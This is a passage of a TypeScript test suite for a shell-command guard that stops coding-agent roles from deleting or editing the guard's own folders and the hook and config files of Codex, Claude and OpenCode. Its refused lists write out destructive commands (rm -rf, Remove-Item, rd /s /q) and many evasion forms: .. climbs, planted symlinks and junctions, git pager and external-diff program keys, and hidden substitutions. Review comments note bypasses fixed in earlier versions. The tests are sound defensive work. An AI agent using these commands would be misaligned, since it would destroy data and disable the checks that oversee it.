    (f) => `rm -rf ${f}`, (f) => `rm -r -- ${f}`, (f) => `rmdir ${f}`, (f) => `mv ${f} /tmp/x`, (f) => `cp -r /tmp/x ${f}`, (f) => `find ${f} -delete`,
    (f) => `rsync -a --delete /tmp/e/ ${f}`, (f) => `cd ${f} && rm -rf extensions`, (f) => `pushd ${f}; echo x > notes.txt`,
  ];
  const ps = ['$env:PI_CODING_AGENT_DIR', '"$env:PI_CODING_AGENT_DIR"', '${env:PI_CODING_AGENT_DIR}', String.raw`"$env:PI_CODING_AGENT_DIR\extensions"`];
  const psWriters: ((f: string) => string)[] = [
    (f) => `Remove-Item -Recurse -Force ${f}`, (f) => `rm -r ${f}`, (f) => `ri ${f} -Recurse`, (f) => String.raw`Move-Item ${f} C:\tmp\x`, (f) => `Set-Location ${f}; Remove-Item -Recurse extensions`,
  ];
  const refused = [
    ...posix.flatMap((f) => posixWriters.map((w) => w(f))),
    ...ps.flatMap((f) => psWriters.map((w) => w(f))),
    'rd /s /q %PI_CODING_AGENT_DIR%', 'rmdir /s /q "%PI_CODING_AGENT_DIR%"', 'rd /s /q !PI_CODING_AGENT_DIR!', String.raw`del /q %PI_CODING_AGENT_DIR%\settings.json`,
    'bash -c "rm -rf $PI_CODING_AGENT_DIR"', 'echo x > "$PI_CODING_AGENT_DIR/settings.json"',
  ];
  const allowed = [
    'echo $PI_CODING_AGENT_DIR', 'ls "$PI_CODING_AGENT_DIR"', 'cd "$PI_CODING_AGENT_DIR" && ls', 'echo "$PI_CODING_AGENT_DIR" > /tmp/where.txt',
    'test -d "$PI_CODING_AGENT_DIR" && echo yes', 'Get-ChildItem $env:PI_CODING_AGENT_DIR', 'PI_CODING_AGENT_DIR=/tmp/x node --test test/a.test.ts',
    'rm -rf $PI_CODING_AGENT_DIRX', 'unset PI_CODING_AGENT_DIR', 'grep -rn PI_CODING_AGENT_DIR cli', 'cb log 1 "guard the PI_CODING_AGENT_DIR folder"',
    'rm -rf /tmp/x; echo $PI_CODING_AGENT_DIR',
  ];
  const wrong = (role: string) => [
    ...refused.filter((c) => evaluate({ tool: 'shell', command: c, role }).allow).map((c) => `must refuse: ${c}`),
    ...allowed.filter((c) => !evaluate({ tool: 'shell', command: c, role }).allow).map((c) => `must allow: ${c}`),
  ];
  for (const role of ['builder', 'reviewer', 'lead']) assert.deepEqual(wrong(role), [], role);
});

// PR 275 re-review: from the 2.x seat folder, .. and a trimmed value climb to the board folder: the guard itself and the
// other seats' folders
test('no seat climbs out of the folder XDG_CONFIG_HOME names', () => {
  const refused = [
    'echo x > $XDG_CONFIG_HOME/../../guard/core.mjs',
    'rm -rf $XDG_CONFIG_HOME/../k2',
    'rm -rf ${XDG_CONFIG_HOME%/*}/k2',
    String.raw`Remove-Item -Recurse $env:XDG_CONFIG_HOME\..\k2`,
    // quoted, deeper, and as each kind of writer names it
    'rm -rf "$XDG_CONFIG_HOME"/../k2',
    'rm -rf "$XDG_CONFIG_HOME/../k2"',
    'rm -rf "$XDG_CONFIG_HOME"/".."/k2',
    'rm -rf ${XDG_CONFIG_HOME}/opencode/../../k2',
    'rm -rf $XDG_CONFIG_HOME/a/b/../../../k2',
    'rm -rf $XDG_CONFIG_HOME//..//k2',
    'rm -rf "$XDG_CONFIG_HOME/my dir/../../k2"',
    'bash -c "rm -rf $XDG_CONFIG_HOME/../k2"',
    String.raw`rm -rf $XDG_CONFIG_HOME/\.\./k2`,
    'tee $XDG_CONFIG_HOME/../../guard/core.mjs<in.txt',
    'cp x.mjs ${XDG_CONFIG_HOME:-$HOME/.config}/../../guard/core.mjs',
    'cd $XDG_CONFIG_HOME/.. && rm -rf k2',
    'cd "$XDG_CONFIG_HOME/../.." && echo x > guard/core.mjs',
    String.raw`rmdir /s /q %XDG_CONFIG_HOME%\..\k2`,
    // trim, replace and substring forms, then a path
    'rm -rf "${XDG_CONFIG_HOME%/*}/k2"',
    'echo x > ${XDG_CONFIG_HOME%%/opencode2-seats*}/guard/core.mjs',
    'rm -rf ${XDG_CONFIG_HOME#x}/k2',
    'rm -rf ${XDG_CONFIG_HOME/k1/k2}/a',
    'rm -rf ${XDG_CONFIG_HOME:0:20}/k2',
    'cd ${XDG_CONFIG_HOME%/*}/k2 && rm -rf opencode',
    String.raw`rmdir /s /q %XDG_CONFIG_HOME:~0,-3%\k2`,
    'rmdir /s /q %XDG_CONFIG_HOME:~0,-3%',
    String.raw`rmdir /s /q !XDG_CONFIG_HOME:k1=k2!`,
    // a long fallback is still the folder
    `rm -rf \${XDG_CONFIG_HOME:-${'/p'.repeat(300)}}`,
    `rm -rf \${XDG_CONFIG_HOME:-${'/p'.repeat(300)}}/opencode`,
    // names that merely hold dots, and a name with a space
    'echo {} > "$XDG_CONFIG_HOME/other/a..b.json"',
    'cp x.json $XDG_CONFIG_HOME/other/...hidden',
    'rm -rf "$XDG_CONFIG_HOME/other/my dir/a.json"',
  ];
  const allowed = [
    'cat $XDG_CONFIG_HOME/../k2/opencode/opencode.json',
    'ls ${XDG_CONFIG_HOME%/*}/k2',
    'cd $XDG_CONFIG_HOME/.. && ls',
    'rm -rf ../build',
    'echo $XDG_CONFIG_HOME ../x',
    'rm -rf $HOME/work/../tmp-build',
  ];
  const wrong = (role: string) => [
    ...refused.filter((c) => evaluate({ tool: 'shell', command: c, role }).allow).map((c) => `must refuse: ${c.slice(0, 90)}`),
    ...allowed.filter((c) => !evaluate({ tool: 'shell', command: c, role }).allow).map((c) => `must allow: ${c}`),
  ];
  for (const role of ['builder', 'reviewer', 'lead']) assert.deepEqual(wrong(role), [], role);
});

// PR 275 third review: a link planted under the seat folder under any name reaches the guard through it, and the guard
// does not resolve links for shell commands. So the whole folder is held: nothing is written or linked under it
test('no seat plants a link under the folder XDG_CONFIG_HOME names, or writes anywhere in it', () => {
  const refused = [
    'ln -s ../.. "$XDG_CONFIG_HOME/up" && echo x > "$XDG_CONFIG_HOME/up/guard/core.mjs"',
    'ln -s ../.. "$XDG_CONFIG_HOME/up"',
    'echo x > "$XDG_CONFIG_HOME/up/guard/core.mjs"',
    'ln -sfn /tmp/other $XDG_CONFIG_HOME/up',
    'ln x.js ${XDG_CONFIG_HOME}/other/h',
    'ln -s "$XDG_CONFIG_HOME/up" /tmp/l',
    'cd "$XDG_CONFIG_HOME" && ln -s ../.. up',
    'cp -rs /tmp/x "$XDG_CONFIG_HOME/up"',
    String.raw`New-Item -ItemType SymbolicLink -Path $env:XDG_CONFIG_HOME\up -Target ..\..`,
    String.raw`New-Item -ItemType HardLink -Path "$env:XDG_CONFIG_HOME\h" -Target C:\x`,
    String.raw`ni -ItemType Junction -Path ${'$'}{env:XDG_CONFIG_HOME}\j -Value ..\..`,
    String.raw`mklink /D %XDG_CONFIG_HOME%\up ..\..`,
    String.raw`cmd /c mklink /J "%XDG_CONFIG_HOME%\up" ..\..`,
    String.raw`mklink /H !XDG_CONFIG_HOME!\h C:\x`,
    'rm -rf $XDG_CONFIG_HOME/other',
    'tee $XDG_CONFIG_HOME/k.txt',
    'mv /tmp/a "$XDG_CONFIG_HOME/a"',
    'tar -xf /tmp/a.tar -C "$XDG_CONFIG_HOME/other"',
    String.raw`Set-Content $env:XDG_CONFIG_HOME\a.txt x`,
    // a copy out of it names it beside a writer, as for ~/.claude-board
    'cp "$XDG_CONFIG_HOME/a" /tmp/',
  ];
  const allowed = [
    'cat "$XDG_CONFIG_HOME/up/x"',
    'ls $XDG_CONFIG_HOME/up',
    'test -e "$XDG_CONFIG_HOME/other/a" && echo y',
    'ln -s ../x build/up',
    String.raw`mklink /D build\up ..\x`,
    'XDG_CONFIG_HOME=/tmp/x node --test test/a.test.ts',
    'export XDG_CONFIG_HOME=/tmp/x',
    'cp x.json "$XDG_CONFIG_HOMEX/a"',
  ];
  const wrong = (role: string) => [
    ...refused.filter((c) => evaluate({ tool: 'shell', command: c, role }).allow).map((c) => `must refuse: ${c}`),
    ...allowed.filter((c) => !evaluate({ tool: 'shell', command: c, role }).allow).map((c) => `must allow: ${c}`),
  ];
  for (const role of ['builder', 'reviewer', 'lead']) assert.deepEqual(wrong(role), [], role);
});

test('a long command about OpenCode config files is judged in time', () => {
  const climbs = [`rm ${'$XDG_CONFIG_HOME/a/'.repeat(10000)}x`, `rm $XDG_CONFIG_HOME${'/a'.repeat(100000)}`, `rm ${'${XDG_CONFIG_HOME%'.repeat(12000)}`, `rm ${'%XDG_CONFIG_HOME:'.repeat(12000)}`, `rm \${XDG_CONFIG_HOME:-${'x'.repeat(200000)}`, `rm \${XDG_CONFIG_HOME:-${'${a}'.repeat(50000)}`];
  for (const c of climbs) {
    const t = process.hrtime.bigint();
    evaluate({ tool: 'shell', command: c, role: 'builder' });
    assert.ok(Number(process.hrtime.bigint() - t) / 1e6 < 5000, c.slice(0, 60));
  }
  const xdg = [`rm ${'${XDG_CONFIG_HOME:-'.repeat(20000)}x`, `rm $XDG_CONFIG_HOME${'/'.repeat(100000)}x`, `rm $XDG_CONFIG_HOME${'/.'.repeat(60000)}x`, `cd \${XDG_CONFIG_HOME:-${'${'.repeat(60000)}`];
  for (const c of [...xdg, `cat ${'opencode/'.repeat(20000)}x`, `echo ${'tui.json '.repeat(20000)}`, `cd ${'$XDG_CONFIG_HOME/'.repeat(10000)}`, `echo x > ~/.config/opencode/${'./'.repeat(60000)}a`]) {
    const t = process.hrtime.bigint();
    evaluate({ tool: 'shell', command: c, role: 'builder' });
    assert.ok(Number(process.hrtime.bigint() - t) / 1e6 < 5000, c.slice(0, 60));
  }
});

// Review 68-M1: an indented patch header is a target too.
test('editTargets reads indented patch headers', () => {
  const p = '*** Begin Patch\n*** Update File: src/a.ts\n@@\n-a\n+b\n  *** Update File: /Users/me/.codex/hooks.json\n@@\n-a\n+b\n*** End Patch';
  assert.deepEqual(editTargets({ command: p }), ['src/a.ts', '/Users/me/.codex/hooks.json']);
  assert.match(String(codex('apply_patch', { command: p }, CODEX)), /fence/);
});

// #4551 (review 68-m1): git is judged in command position, so a read whose search text is "git" passes (these blocked
// after PR 68), while git as the command, under any launcher or spelling, keeps every write form fenced.
const shell = (command: string, role: string) => evaluate({ tool: 'shell', command, role, freshShell: true }).allow;
test('the fence judges git as a command: a search for the word git is a read; git behind a launcher or spelled as a path still writes', () => {
  const reads = ['rg -n git opencode.json', 'grep git .codex/config.toml', 'node cli/cb.ts help git -- .codex', 'cb help git -- .codex',
    // #4923, #5061: text in a read-only search's pattern is not a command, whatever it says
    'rg -n "git add" opencode.json',
    'rg "git" opencode.json', 'grep -rn git status opencode.json', 'nice git log -- opencode.json', 'git "diff" opencode.json'];
  const writes = ['/usr/bin/git add opencode.json', 'git.exe add opencode.json', '"C:/Program Files/Git/cmd/git.exe" add opencode.json',
    'bash -c "git add opencode.json"', 'bash -c "cd x; git add opencode.json"', "sh -c 'git add .codex/config.toml'", 'xargs git add < l opencode.json',
    String.raw`find . -name opencode.json -exec git add {} \;`, 'timeout 5 git add opencode.json', 'cmd /c git add opencode.json',
    'pwsh -Command git add opencode.json', 'pnpm exec git checkout -- opencode.json', 'sudo -u root git add opencode.json',
    'env -u X git add opencode.json', 'GIT_DIR=.git git add opencode.json', 'echo $(git add opencode.json)', '(git add opencode.json)',
    '{ git add opencode.json; }', 'if true; then git add opencode.json; fi', 'time git add opencode.json', '! git add opencode.json',
    'command git add opencode.json', 'nohup git add opencode.json', 'ssh h git add opencode.json', 'npx git add opencode.json',
    'sudo git $SUB opencode.json',
    // the review's fail-closed git forms
    'git -c alias.x=checkout x opencode.json', 'git -C . apply opencode.json', 'git stash push opencode.json', 'git restore opencode.json',
    'git config -f .codex/config.toml a.b c', 'git update-index opencode.json', 'git diff --output=/home/u/.codex/hooks.json',
    'git log --output x opencode.json', 'git -c core.pager="tee ~/.codex/hooks.json" log', 'git show HEAD:x > ~/.codex/hooks.json',
    'cd ~/.claude && git apply p.diff'];
  for (const role of ['builder', 'reviewer', 'lead']) {
    for (const c of reads) assert.equal(shell(c, role), true, `${role}: ${c}`);
    for (const c of writes) assert.equal(shell(c, role), false, `${role}: ${c}`);
  }
  // and through a shim
  assert.equal(codex('Bash', { command: 'rg -n git opencode.json' }, CODEX), true);
  assert.match(String(codex('Bash', { command: 'xargs git add < l opencode.json' }, CODEX)), /fence/);
});

// Review 68-m2: git forms that run a program are writers, however they read.
test('the fence reads git -c program keys, grep -O and program-running git variables as writes; harmless forms stay reads', () => {
  const writes = ['git -c diff.external=./x.sh diff -- opencode.json', 'git -c DIFF.EXTERNAL=./x.sh diff -- opencode.json',
    'git -c "diff.external=./x.sh" diff -- opencode.json', 'git --config-env=diff.external=X diff -- opencode.json',
    'git --config-env core.pager=P log -- opencode.json', 'git -c core.pager=./x.sh log -- opencode.json',
    'git -c core.fsmonitor=./x.sh status opencode.json', 'git -c core.hooksPath=./h status opencode.json',
    'git -c core.sshCommand=./x status opencode.json', 'git -c diff.x.textconv=./x.sh log -p -- opencode.json',
    'git -c include.path=/tmp/c log -- opencode.json', 'git --exec-path=./bin diff -- opencode.json',
    'git grep -O./x.sh foo -- .codex/hooks.json', 'git grep --open-files-in-pager=./x.sh foo -- .codex/hooks.json',
    'git grep -nO foo -- .codex/hooks.json', 'GIT_EXTERNAL_DIFF=./x.sh git diff -- opencode.json', 'GIT_PAGER=./x.sh git log -- opencode.json',
    'env GIT_EXTERNAL_DIFF=./x.sh git diff -- opencode.json', 'GIT_CONFIG_PARAMETERS=x git log -- opencode.json'];
  const reads = ['git -c core.quotepath=off status opencode.json', 'git diff -O.order -- opencode.json', 'GIT_PAGER=cat git log -- opencode.json',
    'git -c core.pager=cat log -- opencode.json', 'git -c core.pager="less -R" log -- opencode.json', 'git grep -n foo -- .codex/hooks.json'];
  for (const c of writes) assert.equal(shell(c, 'builder'), false, c);
  for (const c of reads) assert.equal(shell(c, 'builder'), true, c);
});

// Review 68-m3: a ... segment, bash's $USERPROFILE and an NTFS stream suffix name the fenced file too.
test('the fence folds a ... segment, reads bash $USERPROFILE as home, and drops an NTFS stream suffix', () => {
  const paths = ['~/.codex/.../hooks.json', String.raw`C:\Users\me\.codex\...\hooks.json`, 'C:/Users/me/.codex/hooks.json::$DATA',
    String.raw`C:\Users\me\.codex\hooks.json::$data`, '/home/u/.codex::$INDEX_ALLOCATION/hooks.json', '/home/u/.codex:$I30:$INDEX_ALLOCATION/config.toml'];
  for (const p of paths) {
    assert.ok(editFence(p), `editFence ${p}`);
    assert.match(String(codex('Write', { file_path: p, content: 'x' }, CODEX)), /fence/, `codex ${p}`);
  }
  for (const c of ['echo x > ~/.codex/.../hooks.json', 'echo x > $USERPROFILE/.gemini/settings.json', 'echo x > ${USERPROFILE}/.gemini/settings.json',
    'echo x > ${env:USERPROFILE}/.gemini/settings.json', "echo x > '~/.codex/hooks.json::$DATA'", 'echo x > ~/.codex/hooks.json::',
    'echo x > ~/.codex::$INDEX_ALLOCATION/hooks.json', 'cd ~/.codex::$INDEX_ALLOCATION && echo x > hooks.json']) {
    assert.equal(shell(c, 'builder'), false, c);
  }
  for (const p of ['notes/.../x.md', 'src/a::b.ts']) assert.equal(editFence(p), null, p);
  assert.equal(shell('echo ... > notes.txt', 'builder'), true);
});

// PR 77 review: I1, a command word the shell fills in is an unknown program, judged as git (main blocked these by its
// word match); I2, a backtick around a command hid the fence path (main and head); M1, a function or alias defined on
// the same line moved the writer into another segment.
test('the fence judges a shell-filled command word as git, sees paths inside backticks, and treats a same-line function or alias as a writer', () => {
  const writes = ['$GIT checkout -- opencode.json', '"$GIT" checkout -- opencode.json', '${GIT:-git} checkout -- opencode.json',
    'sudo $GIT checkout -- opencode.json', 'xargs $GIT add < l opencode.json', '$(which git) checkout -- opencode.json',
    '`which git` checkout -- opencode.json',
    'echo `cp x opencode.json`', 'echo `cp x ~/.codex/hooks.json`', 'echo `echo x > .claude/settings.json`', 'v=`cp x ~/.claude/settings.json`',
    'x=`git checkout -- opencode.json`',
    'f() { cp x "$1"; }; f .claude/settings.json', 'alias c=cp; c x .claude/settings.json', 'g() { git checkout -- "$@"; }; g opencode.json',
    'function f { cp x $args }; f opencode.json', 'Set-Alias c Copy-Item; c x opencode.json'];
  const reads = ['$GIT log -- opencode.json', 'echo $HOME opencode.json', '$x = Get-Content ~/.codex/config.toml',
    "$env:X = 'y'; cat opencode.json", 'x=$(cat opencode.json)', 'echo `date` opencode.json', 'rg -n "function opencode" src opencode.json'];
  for (const role of ['builder', 'reviewer', 'lead']) {
    for (const c of writes) assert.equal(shell(c, role), false, `${role}: ${c}`);
    for (const c of reads) assert.equal(shell(c, role), true, `${role}: ${c}`);
  }
});

// PR 77 re-review: a shell-filled word before a writing git subcommand is git in any position (no wrapper list to fall
// behind: main blocked these by its word match); a definition inside quoted text is not a definition; alias -- and hash -p
// define too.
test('the fence judges a shell-filled word before a writing git subcommand as git anywhere; quoted text defines nothing', () => {
  const writes = ['caffeinate $GIT checkout -- opencode.json', 'caffeinate -i $GIT checkout -- .claude/settings.json',
    'arch -arm64 $GIT checkout -- opencode.json', 'taskset 1 $GIT checkout -- opencode.json', 'chrt 1 $GIT checkout -- opencode.json',
    'firejail $GIT checkout -- opencode.json', 'proxychains $GIT checkout -- opencode.json', 'time -p $GIT checkout -- opencode.json',
    '. $GIT checkout -- opencode.json', 'caffeinate `which git` checkout -- opencode.json', 'alias -- c=cp; c x opencode.json',
    'hash -p /bin/cp c; c x opencode.json'];
  const reads = ['caffeinate $GIT log -- opencode.json', 'arch -arm64 $GIT diff opencode.json', 'echo $HOME opencode.json', '$PAGER opencode.json',
    '$x = Get-Content opencode.json', 'grep -E "a|function b" opencode.json', 'node -e "(function f(){})()" opencode.json'];
  for (const role of ['builder', 'reviewer', 'lead']) {
    for (const c of writes) assert.equal(shell(c, role), false, `${role}: ${c}`);
    for (const c of reads) assert.equal(shell(c, role), true, `${role}: ${c}`);
  }
});

// PR 77 round 3: after a shell-filled word, the next word that is not an option decides: any git command (or a filled
// one) is judged with the command-position rule, so merge-file, stage, a read's --output and $SUB write.
// #4795, B2's note: a quoted word that starts with a backtick substitution is a filled word in the git-name place too,
// as one that starts with $( ) is
test('the fence reads a quoted word that starts with a backtick substitution as a filled word', () => {
  const lines = (w: string) => [`${w} checkout -- opencode.json`, `caffeinate ${w} checkout -- opencode.json`, `echo ${w} "$S checkout" opencode.json`,
    `echo ${w} checkout -- opencode.json | sh`, `nice -n 5 ${w} restore .claude/settings.json`];
  for (const role of ['builder', 'reviewer', 'lead']) {
    for (const [dollar, tick] of [['"$(which git)"', '"`which git`"'], ['"$(echo gi)t"', '"`echo gi`t"']]) {
      for (const [i, c] of lines(tick).entries()) {
        assert.equal(shell(lines(dollar)[i], role), false, `${role}: ${lines(dollar)[i]}`);
        assert.equal(shell(c, role), false, `${role}: ${c}`);
      }
    }
    for (const c of ['"`which git`" log -- opencode.json', 'echo "`date`" opencode.json', 'grep "`cat pattern`" "$F" opencode.json', 'cat "`pwd`/opencode.json"'])
      assert.equal(shell(c, role), true, `${role}: ${c}`);
  }
});

// #4802: ; & | and a newline inside a substitution end no command, so they must not cut the filled git word off from the
// path it writes
test('the fence keeps a substitution whole across the separators inside it', () => {
  const words = ['"$(true; echo checkout)x"', '$(true; echo checkout)', '"`true; echo checkout`"', '`true; echo checkout`',
    '"$(true && echo checkout)"', '"$(false || echo checkout)"', '"$(echo checkou | cat)t"', '"$(true & echo checkout)"', '"$(true\necho checkout)x"',
    '"$(case a in a) echo checkout;; esac)x"', '"$(echo \')\'; echo checkout)x"', '"$(: $(true; true); echo checkout)"',
    '"$(echo case; echo checkout)x"', '"$(case a in (a) echo checkout;; esac)x"'];
  // a stray quote or a quoted $( earlier in the line miscounts one way of reading it, never both
  const before = ['', '# don\'t\n', 'true # don\'t\n', 'echo \'$(\'; ', 'echo "\\""; ', 'echo $\'a\\\'b\'; '];
  const reads = ['caffeinate $GIT log -- "$(true; echo opencode.json)"', 'echo "$(cp a b; cat opencode.json)"', 'x="$(git log --oneline | head -1)"; cat opencode.json',
    'cat "$(git rev-parse --show-toplevel || pwd)/opencode.json"', 'for f in $(ls; echo x); do cat $f; done; cat opencode.json',
    'echo "$(git status; git diff opencode.json)"', '# don\'t\ncat opencode.json; git add src/x.ts', 'echo "$(unclosed; git add a"; cat opencode.json'];
  for (const role of ['builder', 'reviewer', 'lead']) {
    for (const w of words) for (const pre of before) {
      const c = `${pre}caffeinate $GIT ${w} -- opencode.json`;
      assert.equal(shell(c, role), false, `${role}: ${JSON.stringify(c)}`);
    }
    for (const c of reads) assert.equal(shell(c, role), true, `${role}: ${JSON.stringify(c)}`);
  }
});

// PR 181 review: anything that fakes the closing paren (a ) in ${ }, in a heredoc body, a comment or a case label) must
// not end the substitution early, whether the command splitter cuts it or the path rule reads a slash in it
test('the fence is not told where a substitution ends by a ) that closes nothing', () => {
  const words = [
    '"$(echo ${X:-)}; echo checkou)t"', '"$(echo ${X#)}; echo checkout)x"', '$(echo ${X:-)}; echo checkout)', '"$(cat <<E\n)\nE\necho checkout)x"',
    '$(cat <<E\n)\nE\necho checkout)', '"$(echo checkout # )\n)x"', '$(echo a # )\necho checkout)', '$(echo \')\'; echo checkout)',
    '"$(echo checkout # )\n </dev/null)x"', '"$(case a in a) echo checkout </dev/null;; esac)x"', '"$(case a in a) echo checkout;; esac)x"',
    '"$(echo checkout </dev/null # ) /\n)x"', '"$(echo \')/\' >/dev/null; echo checkout)x"',
  ];
  // the same cut in the value of a git option, before the subcommand
  const lines = [...words.map((w) => `caffeinate $GIT ${w} -- opencode.json`), 'caffeinate $GIT -C "$(true; pwd)" checkout -- opencode.json',
    'caffeinate $GIT -C $(true; pwd) checkout -- opencode.json', 'caffeinate $GIT --git-dir "$(cd x && pwd)" checkout -- .claude/settings.json',
    // text glued before a bare substitution, an option with its value attached, and the whole line handed to a shell
    'caffeinate $GIT ""$(true; echo checkout) -- opencode.json', 'caffeinate $GIT check$(true; echo out) -- opencode.json',
    'caffeinate $GIT check`true; echo out` -- opencode.json', 'caffeinate $GIT ""`true; echo checkout` -- opencode.json',
    'caffeinate $GIT --git-dir=$(true; pwd)/.git checkout -- opencode.json', 'caffeinate $GIT --work-tree="$(true; pwd)" checkout -- opencode.json',
    'bash -c \'caffeinate $GIT "$(true; echo checkout)x" -- opencode.json\'', '$GIT "$(true; echo checkout)x" -- opencode.json',
    // a bare substitution as an option's value is skipped whole, so the subcommand after it is still read
    'caffeinate $GIT -C $(pwd) checkout -- opencode.json', 'caffeinate $GIT -C `pwd` checkout -- opencode.json', 'caffeinate $GIT --git-dir=$(pwd) checkout -- opencode.json'];
  const reads = ['echo $HOME "$(date)"; cat opencode.json', 'ls $HOME "$(dirname $0)"; cat opencode.json', 'cd "$(git rev-parse --show-toplevel)" && cat opencode.json',
    'git fetch -q && x=$(git fetch -q; git rev-parse HEAD) && cat opencode.json', 'x="$(git log -1; date)"; cat opencode.json',
    'caffeinate $GIT -C "$(pwd)" log -- opencode.json', 'diff $A "$(pwd)/$(date)" opencode.json', 'caffeinate $GIT -C $(pwd) log -- opencode.json',
    'caffeinate $GIT --git-dir=$(pwd)/.git diff opencode.json', 'caffeinate $GIT log `date` -- opencode.json'];
  for (const role of ['builder', 'reviewer', 'lead']) {
    for (const c of lines) assert.equal(shell(c, role), false, `${role}: ${JSON.stringify(c)}`);
    for (const c of reads) assert.equal(shell(c, role), true, `${role}: ${JSON.stringify(c)}`);
  }
});

// #4798: only a slash OUTSIDE every substitution and ${...} makes a filled word a path. One inside (a redirect, a
// ${v/a/b} replacement) says nothing about what the word comes out as
test('the fence does not read a slash inside a substitution as a path', () => {
  const hidden = ['"$(echo checkout </dev/null)x"', '"`echo checkout </dev/null`x"', '"$(echo checkou 2>/dev/null)t"', 'x"$(echo checkout </dev/null)"',
    '"$(echo $(echo checkout </dev/null))x"', '"${S/q/checkout}"', '"$(echo checkout \')\' </dev/null)x"', '"$( (echo checkout) </dev/null)x"',
    '"$(echo checkout </dev/null"'];
  const paths = ['"${A}/${B}"', '"$(pwd)/$(date)"', '"`pwd`/`date`"', '"$(pwd)\\opencode.json"', '"$(cat /tmp/dir)/x"',
    '"${HOME:-/root}/.codex"', '"$ROOT/$NAME"'];
  for (const role of ['builder', 'reviewer', 'lead']) {
    for (const w of hidden) {
      const c = `caffeinate $GIT ${w} -- opencode.json`;
      assert.equal(shell(c, role), false, `${role}: ${c}`);
    }
    for (const w of paths) {
      const c = `ls $HOME ${w} opencode.json`;
      assert.equal(shell(c, role), true, `${role}: ${c}`);
    }
  }
});

// #4795: after a git name held in a variable, a quoted word with a backtick substitution fills the subcommand place as
// one with $( ) does. Each shape is pinned in both spellings: the $( ) one blocked before, the backtick one did not
test('the fence reads a backtick substitution in a quoted subcommand place as it reads the $( ) one', () => {
  const places: [string, string][] = [['`echo checkout`', '$(echo checkout)'], ['`echo checkou`t', '$(echo checkou)t'], ['check`echo out`', 'check$(echo out)'],
    ['`echo che``echo ckout`', '$(echo che)$(echo ckout)'], ['`echo checkout`x', '$(echo checkout)x'], ['x`echo checkout`', 'x$(echo checkout)'],
    ['`echo checkoutx`', '$(echo checkoutx)'], ['`echo checkout x`', '$(echo checkout x)']];
  const before = ['caffeinate $GIT', 'arch -arm64 ${GIT}', 'time -p $GIT --no-pager', 'caffeinate $(which git)', 'caffeinate $GIT -C .'];
  for (const role of ['builder', 'reviewer', 'lead']) {
    for (const b of before) for (const [tick, dollar] of places) for (const place of [`"${dollar}"`, `"${tick}"`]) {
      const c = `${b} ${place} -- opencode.json`;
      assert.equal(shell(c, role), false, `${role}: ${c}`);
    }
    // a read stays a read, and a path beside a substitution is no subcommand, as with $( )
    for (const c of ['caffeinate $GIT log -- "`echo opencode.json`"', 'cat "`pwd`/opencode.json"', 'cat "$(pwd)/opencode.json"', 'cat $HOME/.codex/config.toml "`pwd`/x"',
      'echo "`date`" opencode.json']) assert.equal(shell(c, role), true, `${role}: ${c}`);
  }
});

test('the fence judges a filled word followed by any git command with the command-position rule', () => {
  const writes = ['caffeinate $GIT merge-file opencode.json a b', 'caffeinate $GIT diff --output=opencode.json',
    'caffeinate $GIT log --output=opencode.json', 'caffeinate $GIT show --output=opencode.json HEAD', 'caffeinate $GIT $SUB -- opencode.json',
    'caffeinate $GIT stage opencode.json', 'caffeinate $GIT -C . checkout -- opencode.json', 'caffeinate ${GIT:-git} checkout -- opencode.json',
    'caffeinate $(which git) checkout -- opencode.json'];
  const reads = ['caffeinate $GIT log -- opencode.json', 'caffeinate $GIT show HEAD:opencode.json', 'arch -arm64 $GIT diff opencode.json',
    '$PAGER opencode.json', 'echo $HOME opencode.json', 'echo $HOME is opencode.json', 'cat $HOME/.codex/config.toml', 'echo `date` opencode.json'];
  for (const role of ['builder', 'reviewer', 'lead']) {
    for (const c of writes) assert.equal(shell(c, role), false, `${role}: ${c}`);
    for (const c of reads) assert.equal(shell(c, role), true, `${role}: ${c}`);
  }
});

// PR 77 round 4: after a filled word, only a git command, a bare $VAR / ${VAR} / %VAR% or a ${...} / $(...) / backtick group
// fills the subcommand slot ($HOME/.codex/... is a path, not git); a quoted string that starts with $ is not a command line;
// git's options after a filled word are judged, not skipped; the git 2.53 command list; cmd's %VAR% is a filled word. echo
// of a filled word still counts: what echo prints may be run ($(echo $GIT checkout ...), | sh).
test('the fence reads two filled paths and quoted $( ) paths as reads; judges options after a filled word', () => {
  const writes = ['caffeinate $GIT -c alias.x=checkout x -- opencode.json', 'caffeinate $GIT --config-env=alias.x=V x -- opencode.json',
    'caffeinate $GIT --attr-source HEAD checkout -- opencode.json', 'arch -arm64 $GIT -c alias.x=checkout x -- .claude/settings.json',
    'time -p $GIT --attr-source HEAD restore .codex/config.toml', 'caffeinate $GIT --exec-path=/tmp/x foo opencode.json',
    'caffeinate $GIT credential-store --file=opencode.json store', 'caffeinate $GIT credential-store --file ~/.codex/config.toml store',
    'caffeinate $GIT subtree add --prefix=.opencode/plugins ../p main', 'caffeinate $GIT init-db --template=/tmp/t .codex',
    'caffeinate $G merge-recursive HEAD -- a b opencode.json', '%GIT% checkout -- opencode.json', 'caffeinate %GIT% checkout -- opencode.json',
    'cmd /c "%GIT% checkout -- opencode.json"', 'caffeinate $GIT $SUB -- opencode.json', 'bash -c "$G checkout -- opencode.json"',
    'bash -c "$(which git) checkout -- opencode.json"', 'echo $(caffeinate $GIT checkout -- opencode.json)',
    'echo $GIT checkout -- opencode.json | sh', '$(echo $GIT checkout -- opencode.json)', 'bash <(echo $GIT checkout -- opencode.json)',
    'sh -c "$(echo $GIT checkout -- opencode.json)"', 'caffeinate $(echo --name) cat $GIT checkout -- opencode.json'];
  const reads = [
    'ls $HOME/.codex $HOME/.gemini',
    'diff $HOME/.codex/config.toml $HOME/.codex/config.toml.bak',
    'cat $HOME/.codex/hooks.json $HOME/.agents/hooks.json',
    'head -3 $HOME/.claude/settings.json $PWD/.claude/settings.json',
    'grep -n $PATTERN $HOME/.codex/config.toml',
    'rg $PAT $ROOT/opencode.json',
    'Get-Content $HOME/.codex/config.toml, $HOME/.gemini/settings.json',
    'Compare-Object (Get-Content $env:USERPROFILE/.codex/config.toml) (Get-Content $env:TEMP/c.toml)',
    'jq -s . $HOME/.claude/settings.json $HOME/.claude/settings.local.json',
    'for f in $HOME/.codex/config.toml $HOME/.gemini/settings.json; do wc -l $f; done',
    'sha256sum $REPO/opencode.json $BACKUP/opencode.json',
    'cat "$(git rev-parse --show-toplevel)/.claude/settings.json"',
    'cat "$(git rev-parse --show-toplevel)/opencode.json"',
    'cat "$(pwd)/opencode.json"',
    'cat "$(pwd)"/opencode.json',
    'head -5 "$(dirname $0)/opencode.json"',
    'jq . "$(git rev-parse --show-toplevel)/.agents/hooks.json"',
    'diff opencode.json "$(git rev-parse --show-toplevel)/opencode.json"',
